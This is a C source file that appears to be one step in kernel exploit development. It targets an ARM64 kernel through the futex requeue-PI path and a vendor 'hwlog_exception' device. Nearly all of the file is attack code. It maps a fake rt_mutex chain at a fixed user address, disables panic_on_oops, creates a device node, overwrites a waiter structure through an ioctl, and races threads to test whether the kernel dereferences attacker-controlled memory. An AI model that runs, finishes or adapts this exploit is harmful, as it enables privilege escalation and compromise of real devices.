/* Does the kernel dereference a USERSPACE address when walking waiter->lock?
 *
 * This decides whether we can host the fake rt_mutex in user memory, which is
 * the one object class that is simultaneously "address known" (we chose it) and
 * "content controlled" (we wrote it).  Every previous candidate failed on one of
 * those two axes; user memory satisfies both.
 *
 * ARM64_PAN is compiled in, so a plain kernel load from user memory should fault
 * with a permission fault (ESR EC=0x24) rather than a translation fault.  The
 * distinction matters: a permission fault at OUR address still proves the kernel
 * tried to dereference the value we supplied, and tells us PAN is the only thing
 * in the way.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/sysmacros.h>
#include <time.h>
#include <unistd.h>

#ifndef SCHED_NORMAL
#define SCHED_NORMAL 0
#endif

#define EREC_WRITE_EVENT 0xad01
#define WAITER_OFF       0x380

static long futex6(uint32_t *u, int op, uint32_t v, void *t, uint32_t *u2, uint32_t v3)
{ return syscall(__NR_futex, u, op, v, t, u2, v3); }

static uint32_t *inner, *park, *target;
static volatile int g_tid, g_ready, g_go, g_did_ioctl;
static int g_fd = -1;
static unsigned char g_buf[1288] __attribute__((aligned(64)));
static uint64_t g_lock_val;

static void *thread_owner(void *p)
{
    (void)p;
    *target = 0;
    futex6(target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    usleep(20000);
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    return NULL;
}

static void *thread_T(void *p)
{
    (void)p;
    g_tid = (int)syscall(__NR_gettid);
    *inner = 0;
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    g_ready = 1;

    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    ts.tv_sec += 1;
    futex6(park, FUTEX_WAIT_REQUEUE_PI | FUTEX_CLOCK_REALTIME, 0, &ts, target, 0);

    while (!g_go) __asm__ __volatile__("yield" ::: "memory");
    ioctl(g_fd, EREC_WRITE_EVENT, g_buf);
    g_did_ioctl = 1;
    for (;;) __asm__ __volatile__("yield" ::: "memory");
    return NULL;
}

int main(void)
{
    setvbuf(stdout, NULL, _IONBF, 0);

    /* Prepare a user page whose layout satisfies the two-level chain IF the
     * kernel can read it:
     *     x24 = *(u64 *)(A + 0x10)  -> must be a pointer we can also read
     *     x0  = *(x24 + 0x38)
     * Put A at a known user address and fill both hops. */
    unsigned char *u = mmap((void *)0x20000000, 0x10000,
                            PROT_READ | PROT_WRITE,
                            MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED, -1, 0);
    if (u == MAP_FAILED) { perror("mmap"); return 1; }
    memset(u, 0, 0x10000);

    uint64_t user_A = (uint64_t)(uintptr_t)(u + 0x1000);
    uint64_t hop2   = (uint64_t)(uintptr_t)(u + 0x2000);

    *(uint64_t *)(uintptr_t)(user_A + 0x10) = hop2;      /* *(A+0x10) */
    *(uint64_t *)(uintptr_t)(hop2 + 0x38)   = user_A;    /* *(hop2+0x38) -> back to A */
    printf("[pt] user_A=%#llx hop2=%#llx (both in our own address space)\n",
           (unsigned long long)user_A, (unsigned long long)hop2);

    int sfd = open("/proc/sys/kernel/panic_on_oops", O_WRONLY);
    if (sfd >= 0) { write(sfd, "0\n", 2); close(sfd); }
    printf("[pt] panic_on_oops=0\n");

    g_lock_val = user_A;

    void *pg = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    inner = pg; park = inner + 1; target = inner + 2;

    FILE *f = fopen("/proc/misc", "r");
    int minor = -1;
    if (f) { char l[256]; while (fgets(l, sizeof l, f))
             if (strstr(l, "hwlog_exception")) sscanf(l, "%d", &minor); fclose(f); }
    if (minor < 0) { printf("[pt] no hwlog_exception\n"); return 1; }
    mknod("/tmp/hwlog_exc", S_IFCHR|0666, makedev(10, minor));
    g_fd = open("/tmp/hwlog_exc", O_RDWR);
    printf("[pt] fd=%d minor=%d\n", g_fd, minor);

    memset(g_buf, 0, sizeof g_buf);
    uint64_t *w = (uint64_t *)(g_buf + WAITER_OFF);
    w[0x38/8] = g_lock_val;
    *(uint32_t *)((char *)w + 0x40) = 139;

    pthread_t t, o;
    pthread_create(&o, NULL, thread_owner, NULL);
    pthread_create(&t, NULL, thread_T, NULL);
    while (!g_ready) sched_yield();
    usleep(40000);
    long r = futex6(park, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, target, *park);
    printf("[pt] requeue=%ld errno=%d\n", r, errno);

    g_go = 1;
    for (int i = 0; i < 600 && !g_did_ioctl; i++) usleep(5000);

    struct { uint32_t size, pol; uint64_t fl; int32_t nice; uint32_t prio;
             uint64_t rt, dl, per; } a;
    memset(&a, 0, sizeof a);
    a.size = sizeof a; a.pol = SCHED_NORMAL; a.nice = 19;
    syscall(__NR_sched_setattr, g_tid, &a, 0);
    printf("[pt] RETURNED (no fault)\n");
    fflush(stdout);
    for (;;) pause();
    return 0;
}
